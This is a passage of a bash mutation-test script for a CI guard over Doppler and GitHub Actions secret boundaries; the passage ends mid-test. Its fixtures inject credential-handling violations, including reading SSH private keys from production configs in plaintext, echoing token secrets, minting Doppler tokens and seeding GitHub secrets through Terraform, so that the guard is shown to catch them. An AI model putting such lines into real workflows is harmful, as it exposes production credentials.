if mutate g7d-dc-token-mint "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler configs tokens create g7-dc -p soleur-deploy-channel -c prd --plain > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7d-dc.tsv" ""
  mutant_red g7d-dc-token-mint wf_row "$T/mut/g7d-dc.tsv" "G7d:"
fi

MUTDIR="$(fixcopy g7e-dc)"; assert_fixture_dir "$MUTDIR"
if mutate g7e-dc-cross-project-reference "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          doppler secrets set K='"'"'${soleur-deploy-channel.prd.KEY}'"'"' -p soleur -c prd_terraform --silent >/dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7e-dc.tsv" ""
  mutant_red g7e-dc-cross-project-reference wf_row "$T/mut/g7e-dc.tsv" "G7e:"
fi

MUTDIR="$(fixcopy g7i-al)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-allowlist-drop "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 2 \
   's/\|soleur-deploy-channel\)/)/'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-al.tsv" ""
  mutant_red g7i-allowlist-drop wf_clause "$T/mut/g7i-al.tsv" "G7i:" allow-list
fi

MUTDIR="$(fixcopy g7i-tok)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-empty-token-neutered "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 2 \
   's/-z "\$\{DP_DEPLOY_CHANNEL:-\}"/-n "nonempty"/'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-tok.tsv" ""
  mutant_red g7i-empty-token-neutered wf_clause "$T/mut/g7i-tok.tsv" "G7i:" empty-token
fi

MUTDIR="$(fixcopy g7i-prdtf)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-prd-terraform-read "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 2 \
   's/-c prd\)/-c prd_terraform)/'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-prdtf.tsv" ""
  mutant_red g7i-prd-terraform-read wf_clause "$T/mut/g7i-prdtf.tsv" "G7i:" no-prd_terraform
fi

# Review round 1: the new G7i totality limbs. The first appends a SECOND `doppler`
# invocation inside the arm pointed at a different project+config -- presence-style
# limbs stay green on it; only argv-totality can fire (no-prd_terraform must not).
MUTDIR="$(fixcopy g7i-argv)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-argv-second-read "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 1 \
   '/-p soleur-deploy-channel -c prd\)/a\          doppler secrets download --no-file --format json -p soleur -c stg > \/dev\/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-argv.tsv" ""
  mutant_red g7i-argv-second-read wf_clause "$T/mut/g7i-argv.tsv" "G7i:" argv-totality no-prd_terraform
fi

# The second plants a `fi`-initial line inside a `<<-` heredoc mid-arm: the extractor's
# if/fi depth count ends the arm there, the terminal emit falls outside it, and only
# arm-totality can fire (no-download must not -- the download precedes the insertion).
# The inserted lines stay INDENTED so the fixture's run: | block still parses as YAML.
MUTDIR="$(fixcopy g7i-trunc)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-arm-truncated-by-heredoc-fi "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 3 \
   '/emit source "tier_b_deploy_channel"/i\          cat <<-HDEOF\n          fi\n          HDEOF'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-trunc.tsv" ""
  mutant_red g7i-arm-truncated-by-heredoc-fi wf_clause "$T/mut/g7i-trunc.tsv" "G7i:" arm-totality no-download
fi

# Fix round (structural-enum seat): a `doppler` invocation WITHOUT a verb the old
# site regex named -- `doppler secrets -p soleur -c stg` is a real read the
# `secrets get|download|set|run` alternation skipped. argv-totality must still fire
# (no-prd_terraform must not: stg is not prd_terraform).
MUTDIR="$(fixcopy g7i-argvnv)"; assert_fixture_dir "$MUTDIR"
if mutate g7i-argv-verbless-read "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 1 \
   '/-p soleur-deploy-channel -c prd\)/a\          doppler secrets -p soleur -c stg > \/dev\/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7i-argvnv.tsv" ""
  mutant_red g7i-argv-verbless-read wf_clause "$T/mut/g7i-argvnv.tsv" "G7i:" argv-totality no-prd_terraform
fi

# G7c2: a github_actions_* secret resource INSIDE the file that declares the narrow
# project -- the TF-seeded bypass the new row exists to ban. Sibling narrow-project
# files stay clean, so G7c2 alone reds.
MUTDIR="$(fixcopy g7c2-gha)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_secret" "dc_seed" {\n  repository      = "soleur"\n  secret_name     = "DOPPLER_TOKEN_DEPLOY_CHANNEL"\n  plaintext_value = "seed"\n}\n' >> "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"
if fixture_written g7c2-gha-secret-in-narrow-file "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-gha.tsv" ""
  mutant_red g7c2-gha-secret-in-narrow-file wf_row "$T/mut/g7c2-gha.tsv" "G7c2:"
fi

# Fix round: the same seed in a SIBLING .tf that declares no narrow project -- the
# narrow-file limb alone never saw it; the seed-anywhere limb is the only row that
# can red it.
MUTDIR="$(fixcopy g7c2-sib)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_environment_secret" "dc_seed" {\n  repository      = "soleur"\n  environment     = "deploy-channel"\n  secret_name     = "DOPPLER_TOKEN_DEPLOY_CHANNEL"\n  plaintext_value = "seed"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-seed.tf"
if fixture_written g7c2-gha-env-secret-sibling-file "$MUTDIR/tree/apps/web-platform/infra/zz-gha-seed.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-sib.tsv" ""
  mutant_red g7c2-gha-env-secret-sibling-file wf_row "$T/mut/g7c2-sib.tsv" "G7c2:"
fi

# Fix round: the ORGANIZATION spelling the first G7_GHA draft never named, inside the
# narrow-declaring file. The body names no deploy-channel surface, so only the widened
# type set can red it.
MUTDIR="$(fixcopy g7c2-org)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_organization_secret" "dc_org" {\n  secret_name     = "ORG_SEED"\n  plaintext_value = "seed"\n  visibility      = "all"\n}\n' >> "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"
if fixture_written g7c2-gha-org-secret-in-narrow-file "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-org.tsv" ""
  mutant_red g7c2-gha-org-secret-in-narrow-file wf_row "$T/mut/g7c2-org.tsv" "G7c2:"
fi

# Fix round 2: the CODESPACES family the widened G7_GHA now names, inside the
# narrow-declaring file. The body names no deploy-channel surface, so only the
# widened type set can red it (same isolation as the organization mutant).
MUTDIR="$(fixcopy g7c2-cs)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_codespaces_secret" "cs_seed" {\n  secret_name     = "CS_SEED"\n  plaintext_value = "seed"\n}\n' >> "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"
if fixture_written g7c2-codespaces-secret-in-narrow-file "$MUTDIR/tree/apps/web-platform/infra/deploy-channel-environment.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-cs.tsv" ""
  mutant_red g7c2-codespaces-secret-in-narrow-file wf_row "$T/mut/g7c2-cs.tsv" "G7c2:"
fi

# Fix round 2: the same env-secret seed in `.tf.json` spelling -- tf_files never
# reads JSON and terraform fmt ignores it, so no resource-block limb sees it; the
# co-mention arm of the `.tf.json` refusal loop is the only row that can red it.
MUTDIR="$(fixcopy g7c2-js)"; assert_fixture_dir "$MUTDIR"
printf '{"resource":{"github_actions_environment_secret":{"dc_seed":{"repository":"soleur","environment":"deploy-channel","secret_name":"DOPPLER_TOKEN_DEPLOY_CHANNEL","plaintext_value":"seed"}}}}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-seed.tf.json"
if fixture_written g7c2-tfjson-env-secret-seed "$MUTDIR/tree/apps/web-platform/infra/zz-gha-seed.tf.json"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-js.tsv" ""
  mutant_red g7c2-tfjson-env-secret-seed wf_row "$T/mut/g7c2-js.tsv" "G7c2:"
fi

# Fix round 3 verification: the `\b`-anchored seed regex missed the idiomatic prefixed
# label `prd_deploy_channel` (`_` is a word character, so `\b` fails before `deploy`) --
# a sibling-file env-secret seed spelling its target that way evaded both limbs. The
# `(?<![A-Za-z0-9])` lookbehind matches it; this mutant proves the prefixed shape reds.
MUTDIR="$(fixcopy g7c2-pref)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_environment_secret" "pref_seed" {\n  secret_name     = "DOPPLER_TOKEN_DEPLOY_CHANNEL"\n  environment     = "prd_deploy_channel"\n  plaintext_value = "seed"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-pref.tf"
if fixture_written g7c2-prefixed-label-seed "$MUTDIR/tree/apps/web-platform/infra/zz-gha-pref.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-pref.tsv" ""
  mutant_red g7c2-prefixed-label-seed wf_row "$T/mut/g7c2-pref.tsv" "G7c2:"
fi
# MUST-PASS twin: the lookbehind must still exclude the alphanumeric-prefixed
# `redeploy-channel`/`undeploy_channel` -- a guard that reds every `...deploy-channel...`
# substring would false-positive on those unrelated environment names inside a secret
# body. G7c2 has to stay GREEN here (only its row is checked; the fixture is otherwise
# the compliant control).
MUTDIR="$(fixcopy g7c2-nopref)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_environment_secret" "redeploy_seed" {\n  secret_name     = "REDEPLOY_TOKEN"\n  environment     = "redeploy-channel"\n  plaintext_value = "seed"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-redeploy.tf"
if fixture_written g7c2-redeploy-exclusion "$MUTDIR/tree/apps/web-platform/infra/zz-gha-redeploy.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-nopref.tsv" ""
  if awk -F'\t' 'index($2, "G7c2:") == 1 && $1 == "ok" { c = 1 } END { exit c ? 0 : 1 }' "$T/mut/g7c2-nopref.tsv"; then
    pass "M-g7c2-redeploy-exclusion-must-pass: G7c2 stays GREEN on an env-secret body mentioning redeploy-channel (alphanumeric prefix excluded by the lookbehind)"
  else
    fail "M-g7c2-redeploy-exclusion-must-pass: G7c2 reds an unrelated redeploy-channel mention" "$(grep -E '^(FAIL)' "$T/mut/g7c2-nopref.tsv" | cut -c1-240)"
  fi
fi

# G1d-bis: drop ONLY the `deployment_branch_policy { custom_branch_policies = true }`
# block from one environment -- G1d's policy RESOURCE survives, so the new row is the
# only one that can see the named list is no longer activated.
MUTDIR="$(fixcopy g1d-bis)"; assert_fixture_dir "$MUTDIR"
if mutate g1d-bis-custom-policies-dropped "$MUTDIR/tree/apps/web-platform/infra/environments.tf" 4 \
   '/github_repository_environment" "deploy_channel"/,$ { /deployment_branch_policy \{/,/^  \}/d }'; then
  fixcensus "$MUTDIR" "$T/mut/g1dbis.tsv" ""
  mutant_red g1d-bis-custom-policies-dropped wf_row "$T/mut/g1dbis.tsv" "G1d-bis:"
fi

# ── #10582 G1b ssh-bridge mutants (Guard 1): fourth G7 project & ssh-bridge env ────────
MUTDIR="$(fixcopy g7c-ssh)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "ssh_leak" {\n  project = doppler_project.ssh_bridge.name\n  config  = "prd"\n  name    = "X"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-ssh.tf"
if fixture_written g7c-ssh-secret-on-project "$MUTDIR/tree/apps/web-platform/infra/zz-ssh.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c-ssh.tsv" ""
  mutant_red g7c-ssh-secret-on-project wf_row "$T/mut/g7c-ssh.tsv" "G7c:"
fi

MUTDIR="$(fixcopy g7d-ssh)"; assert_fixture_dir "$MUTDIR"
if mutate g7d-ssh-token-mint "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler configs tokens create g7-ssh -p soleur-ssh-bridge -c prd --plain > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7d-ssh.tsv" ""
  mutant_red g7d-ssh-token-mint wf_row "$T/mut/g7d-ssh.tsv" "G7d:"
fi

MUTDIR="$(fixcopy g7e-ssh)"; assert_fixture_dir "$MUTDIR"
if mutate g7e-ssh-cross-project-reference "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          doppler secrets set K='"'"'${soleur-ssh-bridge.prd.KEY}'"'"' -p soleur -c prd_terraform --silent >/dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g7e-ssh.tsv" ""
  mutant_red g7e-ssh-cross-project-reference wf_row "$T/mut/g7e-ssh.tsv" "G7e:"
fi

MUTDIR="$(fixcopy g7c2-ssh-sib)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_environment_secret" "ssh_seed" {\n  repository      = "soleur"\n  environment     = "ssh-bridge"\n  secret_name     = "DOPPLER_TOKEN_SSH_BRIDGE"\n  plaintext_value = "seed"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-ssh-seed.tf"
if fixture_written g7c2-ssh-gha-env-secret-sibling-file "$MUTDIR/tree/apps/web-platform/infra/zz-gha-ssh-seed.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-ssh-sib.tsv" ""
  mutant_red g7c2-ssh-gha-env-secret-sibling-file wf_row "$T/mut/g7c2-ssh-sib.tsv" "G7c2:"
fi

MUTDIR="$(fixcopy g7c2-ssh-js)"; assert_fixture_dir "$MUTDIR"
printf '{"resource":{"github_actions_environment_secret":{"ssh_seed":{"repository":"soleur","environment":"ssh-bridge","secret_name":"DOPPLER_TOKEN_SSH_BRIDGE","plaintext_value":"seed"}}}}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-ssh-seed.tf.json"
if fixture_written g7c2-ssh-tfjson-env-secret-seed "$MUTDIR/tree/apps/web-platform/infra/zz-gha-ssh-seed.tf.json"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-ssh-js.tsv" ""
  mutant_red g7c2-ssh-tfjson-env-secret-seed wf_row "$T/mut/g7c2-ssh-js.tsv" "G7c2:"
fi

MUTDIR="$(fixcopy g7k-ssh-env)"; assert_fixture_dir "$MUTDIR"
if mutate g7k-ssh-env-prevent-destroy-dropped "$MUTDIR/tree/apps/web-platform/infra/ssh-bridge-environment.tf" 1 '/^resource "doppler_environment" "ssh_bridge_prd"/,/^}/{/^    prevent_destroy = true$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g7k-ssh-env.tsv" ""
  mutant_red g7k-ssh-env-prevent-destroy-dropped g7k_red_because "$T/mut/g7k-ssh-env.tsv" "doppler_environment.ssh_bridge_prd (soleur-ssh-bridge) has no lifecycle"
fi

MUTDIR="$(fixcopy g1d-ssh-pol)"; assert_fixture_dir "$MUTDIR"
if mutate g1d-ssh-policy-removed "$MUTDIR/tree/apps/web-platform/infra/environments.tf" 5 '/^resource "github_repository_environment_deployment_policy" "ssh_bridge_main"/,/^\}/d'; then
  fixcensus "$MUTDIR" "$T/mut/g1d-ssh-pol.tsv" ""
  mutant_red g1d-ssh-policy-removed wf_row "$T/mut/g1d-ssh-pol.tsv" "G1d:"
fi

# G7d infra-scripts bootstrap limb (#10582 review): a repo-level `gh secret set` (missing --env)
# inside apps/web-platform/infra/scripts/*-bootstrap.sh naming soleur-ssh-bridge must red G7d.
MUTDIR="$(fixcopy g7d-ssh-boot)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/apps/web-platform/infra/scripts"
printf '#!/usr/bin/env bash\n# soleur-ssh-bridge\ngh secret set DOPPLER_TOKEN_SSH_BRIDGE\n' > "$MUTDIR/tree/apps/web-platform/infra/scripts/zz-ssh-bootstrap.sh"
if fixture_written g7d-ssh-bootstrap-repo-level "$MUTDIR/tree/apps/web-platform/infra/scripts/zz-ssh-bootstrap.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g7d-ssh-boot.tsv" ""
  mutant_red g7d-ssh-bootstrap-repo-level wf_row "$T/mut/g7d-ssh-boot.tsv" "G7d:"
fi

# MUST-PASS: alphanumeric-prefixed `myssh-bridge` env-secret in a sibling .tf stays GREEN on both G7c and G7c2
# (pins the exclusion side of G7_SSH_SEED's `(?<![A-Za-z0-9])` lookbehind, mirroring g7c2-redeploy-exclusion).
MUTDIR="$(fixcopy g7c2-ssh-ok)"; assert_fixture_dir "$MUTDIR"
printf 'resource "github_actions_environment_secret" "myssh_seed" {\n  secret_name     = "MYSSH_TOKEN"\n  environment     = "myssh-bridge"\n  plaintext_value = "seed"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-gha-myssh.tf"
if fixture_written g7c2-ssh-prefix-exclusion "$MUTDIR/tree/apps/web-platform/infra/zz-gha-myssh.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g7c2-ssh-ok.tsv" ""
  if awk -F'\t' 'index($2, "G7c:") == 1 && $1 == "ok" { c1 = 1 } index($2, "G7c2:") == 1 && $1 == "ok" { c2 = 1 } END { exit (c1 && c2) ? 0 : 1 }' "$T/mut/g7c2-ssh-ok.tsv"; then
    pass "M-g7c2-ssh-prefix-exclusion-must-pass: G7c and G7c2 stay GREEN on alphanumeric-prefixed myssh-bridge"
  else
    fail "M-g7c2-ssh-prefix-exclusion-must-pass: G7c/G7c2 red an unrelated myssh-bridge mention" "$(grep -E '^(FAIL)' "$T/mut/g7c2-ssh-ok.tsv" | cut -c1-240)"
  fi
fi

# ── #10582 G1b PR-B: G1g composite walk, widened G1l (SSH trio), G1j-ssh, and G8h-ssh mutants ──
# Split literals on every SSH trio stem so this census file never holds contiguous literal stems
# when PR-D widens tests/scripts/trio-baseline.tsv's @stems.
MUTDIR="$(fixcopy g1g-ssh-comp)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ssh-bad"
printf 'name: bad\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: doppler secrets get ''DEPLOY_SSH_''PRIVATE_KEY -p soleur -c prd_terraform --plain\n' > "$MUTDIR/tree/.github/actions/zz-ssh-bad/action.yml"
if fixture_written g1g-ssh-composite-prd-tf "$MUTDIR/tree/.github/actions/zz-ssh-bad/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1g-ssh-comp.tsv" ""
  mutant_red g1g-ssh-composite-prd-tf wf_row "$T/mut/g1g-ssh-comp.tsv" "G1g:"
  g8_cause g1g-ssh-composite-prd-tf "$T/mut/g1g-ssh-comp.tsv" "G1g:" "zz-ssh-bad/action.yml::step[0]"
fi

MUTDIR="$(fixcopy g1g-ssh-envcfg)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ssh-envcfg"
printf 'name: bad-env\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      env:\n        DOPPLER_CONFIG: prd_terraform\n      run: doppler secrets get ''CI_SSH_ACCESS_''TOKEN_ID --plain\n' > "$MUTDIR/tree/.github/actions/zz-ssh-envcfg/action.yml"
if fixture_written g1g-ssh-composite-env-cfg "$MUTDIR/tree/.github/actions/zz-ssh-envcfg/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1g-ssh-envcfg.tsv" ""
  mutant_red g1g-ssh-composite-env-cfg wf_row "$T/mut/g1g-ssh-envcfg.tsv" "G1g:"
  g8_cause g1g-ssh-composite-env-cfg "$T/mut/g1g-ssh-envcfg.tsv" "G1g:" "zz-ssh-envcfg/action.yml::step[0]"
fi

MUTDIR="$(fixcopy g1g-ssh-flagpre)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ssh-flagpre"
printf 'name: bad-flagpre\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: doppler -p soleur secrets get -c prd_terraform OTHER_KEY "''DEPLOY_SSH_''PRIVATE_KEY" --plain\n' > "$MUTDIR/tree/.github/actions/zz-ssh-flagpre/action.yml"
if fixture_written g1g-ssh-flags-before-name "$MUTDIR/tree/.github/actions/zz-ssh-flagpre/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1g-ssh-flagpre.tsv" ""
  mutant_red g1g-ssh-flags-before-name wf_row "$T/mut/g1g-ssh-flagpre.tsv" "G1g:"
  g8_cause g1g-ssh-flags-before-name "$T/mut/g1g-ssh-flagpre.tsv" "G1g:" "zz-ssh-flagpre/action.yml::step[0]"
fi

MUTDIR="$(fixcopy g1g-ssh-inline)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ssh-inline"
printf 'name: bad-inline\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: |\n        export DOPPLER_CONFIG=prd_terraform\n        doppler secrets get ''CI_SSH_ACCESS_''TOKEN_SECRET --plain\n' > "$MUTDIR/tree/.github/actions/zz-ssh-inline/action.yml"
if fixture_written g1g-ssh-inline-env "$MUTDIR/tree/.github/actions/zz-ssh-inline/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1g-ssh-inline.tsv" ""
  mutant_red g1g-ssh-inline-env wf_row "$T/mut/g1g-ssh-inline.tsv" "G1g:"
  g8_cause g1g-ssh-inline-env "$T/mut/g1g-ssh-inline.tsv" "G1g:" "zz-ssh-inline/action.yml::step[0]"
fi

# MUST-PASS control: composite action reading SSH trio from Tier-B soleur-ssh-bridge/prd stays GREEN on G1g.
MUTDIR="$(fixcopy g1g-ssh-ok)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ssh-ok"
printf 'name: ok-ssh\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: doppler secrets get ''DEPLOY_SSH_''PRIVATE_KEY -p soleur-ssh-bridge -c prd --plain\n' > "$MUTDIR/tree/.github/actions/zz-ssh-ok/action.yml"
if fixture_written g1g-ssh-composite-ok "$MUTDIR/tree/.github/actions/zz-ssh-ok/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1g-ssh-ok.tsv" ""
  if awk -F'\t' 'index($2, "G1g:") == 1 && $1 == "ok" { ok = 1 } END { exit ok ? 0 : 1 }' "$T/mut/g1g-ssh-ok.tsv"; then
    pass "M-g1g-ssh-composite-ok-must-pass: G1g stays GREEN on composite action reading soleur-ssh-bridge/prd"
  else
    fail "M-g1g-ssh-composite-ok-must-pass: G1g red a compliant soleur-ssh-bridge/prd composite read" "$(grep -E '^(FAIL)' "$T/mut/g1g-ssh-ok.tsv" | cut -c1-240)"
  fi
fi

MUTDIR="$(fixcopy g1l-ssh-noenv)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo "$''CI_SSH_ACCESS_''TOKEN_SECRET"\n' > "$MUTDIR/tree/.github/workflows/zz-ssh-noenv.yml"
if fixture_written g1l-ssh-trio-noenv "$MUTDIR/tree/.github/workflows/zz-ssh-noenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-ssh-noenv.tsv" ""
  mutant_red g1l-ssh-trio-noenv wf_row "$T/mut/g1l-ssh-noenv.tsv" "G1l:"
  g8_cause g1l-ssh-trio-noenv "$T/mut/g1l-ssh-noenv.tsv" "G1l:" "zz-ssh-noenv.yml::bad"
fi

MUTDIR="$(fixcopy g1l-ssh-expr)"; assert_fixture_dir "$MUTDIR"
printf "name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: \${{ inputs.e || 'ssh-bridge' }}\n    steps:\n      - run: echo \"\$""DEPLOY_SSH_""PRIVATE_KEY\"\n" > "$MUTDIR/tree/.github/workflows/zz-ssh-expr.yml"
if fixture_written g1l-ssh-trio-exprenv "$MUTDIR/tree/.github/workflows/zz-ssh-expr.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-ssh-expr.tsv" ""
  mutant_red g1l-ssh-trio-exprenv wf_row "$T/mut/g1l-ssh-expr.tsv" "G1l:"
  g8_cause g1l-ssh-trio-exprenv "$T/mut/g1l-ssh-expr.tsv" "G1l:" "zz-ssh-expr.yml::bad"
fi

MUTDIR="$(fixcopy g1j-ssh-noenv)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: ./.github/actions/cf-tunnel-ssh-bridge\n        with:\n          doppler-token-ssh-bridge: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n' > "$MUTDIR/tree/.github/workflows/zz-bridge-noenv.yml"
if fixture_written g1j-ssh-noenv "$MUTDIR/tree/.github/workflows/zz-bridge-noenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1j-ssh-noenv.tsv" ""
  mutant_red g1j-ssh-noenv wf_row "$T/mut/g1j-ssh-noenv.tsv" "G1j-ssh:"
  g8_cause g1j-ssh-noenv "$T/mut/g1j-ssh-noenv.tsv" "G1j-ssh:" "cause=non_literal_env"
fi

MUTDIR="$(fixcopy g1j-ssh-expr)"; assert_fixture_dir "$MUTDIR"
printf "name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: \${{ inputs.x && 'ssh-bridge' || '' }}\n    steps:\n      - uses: ./.github/actions/cf-tunnel-ssh-bridge\n        with:\n          doppler-token-ssh-bridge: \${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n" > "$MUTDIR/tree/.github/workflows/zz-bridge-expr.yml"
if fixture_written g1j-ssh-exprenv "$MUTDIR/tree/.github/workflows/zz-bridge-expr.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1j-ssh-expr.tsv" ""
  mutant_red g1j-ssh-exprenv wf_row "$T/mut/g1j-ssh-expr.tsv" "G1j-ssh:"
  g8_cause g1j-ssh-exprenv "$T/mut/g1j-ssh-expr.tsv" "G1j-ssh:" "cause=non_literal_env"
fi

MUTDIR="$(fixcopy g1j-ssh-noin)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: ssh-bridge\n    steps:\n      - uses: ./.github/actions/cf-tunnel-ssh-bridge\n        with:\n          server-ip: "10.0.1.99"\n' > "$MUTDIR/tree/.github/workflows/zz-bridge-noin.yml"
if fixture_written g1j-ssh-missing-input "$MUTDIR/tree/.github/workflows/zz-bridge-noin.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1j-ssh-noin.tsv" ""
  mutant_red g1j-ssh-missing-input wf_row "$T/mut/g1j-ssh-noin.tsv" "G1j-ssh:"
  g8_cause g1j-ssh-missing-input "$T/mut/g1j-ssh-noin.tsv" "G1j-ssh:" "cause=missing_or_wrong_token_input"
fi

MUTDIR="$(fixcopy g1j-ssh-unnorm)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: ssh-bridge\n    steps:\n      - uses: ./.github/actions/./cf-tunnel-ssh-bridge\n        with:\n          doppler-token-ssh-bridge: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n' > "$MUTDIR/tree/.github/workflows/zz-bridge-unnorm.yml"
if fixture_written g1j-ssh-unnorm-path "$MUTDIR/tree/.github/workflows/zz-bridge-unnorm.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1j-ssh-unnorm.tsv" ""
  mutant_red g1j-ssh-unnorm-path wf_row "$T/mut/g1j-ssh-unnorm.tsv" "G1j-ssh:"
  g8_cause g1j-ssh-unnorm-path "$T/mut/g1j-ssh-unnorm.tsv" "G1j-ssh:" "cause=non_canonical_uses"
fi

MUTDIR="$(fixcopy g1j-ssh-wrap)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-bridge-wrap"
printf 'name: wrap\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/cf-tunnel-ssh-bridge\n' > "$MUTDIR/tree/.github/actions/zz-bridge-wrap/action.yml"
if fixture_written g1j-ssh-composite-wrap "$MUTDIR/tree/.github/actions/zz-bridge-wrap/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1j-ssh-wrap.tsv" ""
  mutant_red g1j-ssh-composite-wrap wf_row "$T/mut/g1j-ssh-wrap.tsv" "G1j-ssh:"
  g8_cause g1j-ssh-composite-wrap "$T/mut/g1j-ssh-wrap.tsv" "G1j-ssh:" "cause=composite_wrapper_forbidden"
fi

mutant_red g1j-ssh-empty-scan wf_row "$T/empty-gh.tsv" "G1j-ssh:"

MUTDIR="$(fixcopy g8h-ssh-env)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: ssh-bridge\n    steps:\n      - name: rogue\n        env:\n          T: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n        run: echo ok\n' > "$MUTDIR/tree/.github/workflows/zz-ssh-rogue.yml"
if fixture_written g8h-ssh-unlisted-env "$MUTDIR/tree/.github/workflows/zz-ssh-rogue.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-env.tsv" ""
  mutant_red g8h-ssh-unlisted-env wf_row "$T/mut/g8h-ssh-env.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-unlisted-env "$T/mut/g8h-ssh-env.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
